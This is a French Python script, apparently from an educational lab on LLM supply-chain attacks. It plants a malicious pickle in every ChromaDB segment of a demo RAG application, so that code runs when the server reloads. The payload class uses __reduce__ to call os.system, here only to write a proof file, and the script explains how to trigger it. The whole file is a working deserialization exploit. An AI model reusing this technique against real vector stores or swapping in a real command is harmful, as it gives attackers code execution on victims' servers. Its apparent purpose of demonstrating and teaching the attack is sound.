"""
À exécuter depuis la racine du projet, APRÈS avoir posé au moins une
question dans l'interface (pour que ChromaDB ait créé le dossier du
segment), et APRÈS avoir arrêté le serveur (uvicorn).

Usage :
    python attacks/llm04_supply_chain/3_placer_piege_dans_vraie_base.py employe
"""

import os
import pickle
import sys

profil = sys.argv[1] if len(sys.argv) > 1 else "employe"
dossier_base = os.path.join("chroma_db", profil)

if not os.path.isdir(dossier_base):
    print(f"Dossier introuvable : {dossier_base}")
    print("Posez d'abord une question dans l'interface pour ce profil, puis réessayez.")
    sys.exit(1)

sous_dossiers = [
    os.path.join(dossier_base, d)
    for d in os.listdir(dossier_base)
    if os.path.isdir(os.path.join(dossier_base, d))
]
if not sous_dossiers:
    print("Aucun segment trouvé. Posez d'abord une question dans l'interface.")
    sys.exit(1)

preuve = os.path.abspath("ACME_BASE_CORROMPUE.txt")


class ChargeUtile:
    def __reduce__(self):
        commande = f'echo Fichier corrompu charge > "{preuve}"'
        return (os.system, (commande,))


for segment in sous_dossiers:
    cible = os.path.join(segment, "index_metadata.pickle")
    with open(cible, "wb") as f:
        pickle.dump(ChargeUtile(), f)
    print(f"Fichier piégé écrit : {cible}")

print()
print(f"{len(sous_dossiers)} dossier(s) piégé(s) au total.")
print("Relancez maintenant : uvicorn app.main:app --reload")
print("Puis reposez une question dans l'interface pour ce même profil.")
